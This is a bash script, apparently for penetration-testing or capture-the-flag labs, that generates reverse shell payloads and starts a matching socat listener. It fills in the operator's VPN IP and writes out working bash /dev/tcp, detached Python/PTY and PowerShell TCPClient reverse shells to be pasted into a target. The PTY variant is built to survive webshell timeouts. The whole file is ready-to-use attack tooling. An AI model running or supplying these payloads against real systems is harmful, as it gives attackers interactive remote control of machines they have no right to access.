#!/usr/bin/env bash
# make.sh — reverse shell generator + stable listener (revshells.com payloads)
# usage: make.sh <win-ps-shell|linux-bash-shell|linux-bash-pty> [port]
set -euo pipefail

TYPE="${1:-}"
PORT_ARG="${2:-}"
DIR="$(cd "$(dirname "$0")" && pwd)"
STATE="$DIR/.last_port"
PAYLOADS="$DIR/payloads"
mkdir -p "$PAYLOADS"

case "$TYPE" in
  win-ps-shell|linux-bash-shell|linux-bash-pty) ;;
  *) echo "usage: make.sh <win-ps-shell|linux-bash-shell|linux-bash-pty> [port]"; exit 1 ;;
esac

# ---------- 1. IP selection: tun0 first, then any tun/tap/wg, then default route ----------
IP=""
IFACE=""
for cand in tun0 tun1 tun2 tap0 wg0; do
  out=$(ip -4 -o addr show "$cand" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -1 || true)
  if [ -n "$out" ]; then IP="$out"; IFACE="$cand"; break; fi
done
if [ -z "$IP" ]; then
  line=$(ip -4 -o addr 2>/dev/null | awk '$2 ~ /^(tun|tap|wg)/ {print $2" "$4; exit}' || true)
  if [ -n "$line" ]; then
    IFACE=$(echo "$line" | awk '{print $1}')
    IP=$(echo "$line" | awk '{print $2}' | cut -d/ -f1)
  fi
fi
if [ -z "$IP" ]; then
  route=$(ip -4 route get 1.1.1.1 2>/dev/null || true)
  IFACE=$(echo "$route" | awk '{for(i=1;i<=NF;i++) if($i=="dev"){print $(i+1); exit}}')
  IP=$(echo "$route" | awk '{for(i=1;i<=NF;i++) if($i=="src"){print $(i+1); exit}}')
  if [ -z "$IP" ]; then
    echo "[!] could not determine any local IP"; exit 1
  fi
  echo "[!] no tun/tap interface found — falling back to $IFACE ($IP). Start the OpenVPN tunnel for a proper tun0 IP."
fi

# ---------- 2. Port: explicit arg, or fresh port after the last one used ----------
port_free() {
  python3 - "$1" <<'PY'
import socket, sys
s = socket.socket()
try:
    s.bind(("0.0.0.0", int(sys.argv[1])))
except OSError:
    sys.exit(1)
PY
}

if [ -n "$PORT_ARG" ]; then
  PORT="$PORT_ARG"
  if ! port_free "$PORT"; then
    echo "[!] port $PORT already in use — pick another"
    exit 1
  fi
else
  last=4443
  [ -f "$STATE" ] && last=$(cat "$STATE" 2>/dev/null || echo 4443)
  PORT=$((last + 1))
  for _ in $(seq 1 200); do
    port_free "$PORT" && break
    PORT=$((PORT + 1))
  done
fi
echo "$PORT" > "$STATE"

# ---------- 3. Payload (revshells.com templates, IP/port substituted) ----------
FILE="$PAYLOADS/${TYPE}-${PORT}.txt"
case "$TYPE" in
  linux-bash-shell)
    cat > "$FILE" <<'EOF'
bash -c 'bash -i >& /dev/tcp/__IP__/__PORT__ 0>&1'
EOF
    UPGRADE="python3 -c 'import pty; pty.spawn(\"/bin/bash\")'  ->  Ctrl-Z  ->  stty raw -echo; fg  ->  export TERM=xterm-256color"
    ;;
  linux-bash-pty)
    cat > "$FILE" <<'EOF'
( S=setsid; command -v setsid >/dev/null 2>&1 || S=; if command -v python3 >/dev/null 2>&1; then $S python3 -c 'import os,socket,pty,signal;signal.signal(signal.SIGINT,signal.SIG_DFL);signal.signal(signal.SIGQUIT,signal.SIG_DFL);s=socket.socket();s.connect(("__IP__",__PORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);os.environ["TERM"]="xterm-256color";pty.spawn(["/bin/bash","-i"])' </dev/null >/dev/null 2>&1 & elif env --default-signal=INT,QUIT true >/dev/null 2>&1; then $S env --default-signal=INT,QUIT bash -c 'exec 3<>/dev/tcp/__IP__/__PORT__; script -qec "exec bash -i" /dev/null <&3 >&3 2>&3' </dev/null >/dev/null 2>&1 & elif command -v script >/dev/null 2>&1; then $S bash -c 'exec 3<>/dev/tcp/__IP__/__PORT__; script -qec "exec bash -i" /dev/null <&3 >&3 2>&3' </dev/null >/dev/null 2>&1 & else $S bash -c 'exec 3<>/dev/tcp/__IP__/__PORT__; cat <&3 | bash -i >&3 2>&3' </dev/null >/dev/null 2>&1 & fi )
EOF
    UPGRADE="already a pty shell (Ctrl+C cancels) and detached with setsid — the launcher can die without killing it. python3 preferred, script/plain fallbacks."
    ;;
  win-ps-shell)
    cat > "$FILE" <<'EOF'
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('__IP__',__PORT__);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
EOF
    UPGRADE="PS reverse shell is usable as-is. For a real console: run 'cmd' or use the shell for BloodHound/SharpHound uploads."
    ;;
esac
sed -i "s/__IP__/$IP/g; s/__PORT__/$PORT/g" "$FILE"

# ---------- 4. Stable listener: tmux + socat raw tty (arrow keys/history work) ----------
SESS="revshell-${PORT}"
tmux kill-session -t "$SESS" 2>/dev/null || true
tmux new-session -d -s "$SESS" \
  "socat FILE:\$(tty),raw,echo=0 TCP-LISTEN:${PORT},reuseaddr; printf '\n[listener on ${PORT} exited]\n'; sleep 3d"

# ---------- 5. Summary ----------
echo
echo "[+] target IP : $IP  (via $IFACE)"
echo "[+] port      : $PORT"
echo "[+] payload   : $FILE"
echo "--------------- paste into target ---------------"
cat "$FILE"
echo "-------------------------------------------------"
echo "[+] listener  : tmux session '$SESS' (socat raw tty — stable, arrows/history work)"
echo "    attach    : tmux attach -t $SESS   (Ctrl-b d to detach)"
echo "[+] shell upg : $UPGRADE"
if [ "$TYPE" = "linux-bash-pty" ]; then
  echo "[i] this payload detaches itself (setsid) and gives a pty shell, so a"
  echo "    webshell/HTTP-command timeout will not kill the shell. The TUI"
  echo "    (./shell) does the same automatically for any raw payload."
fi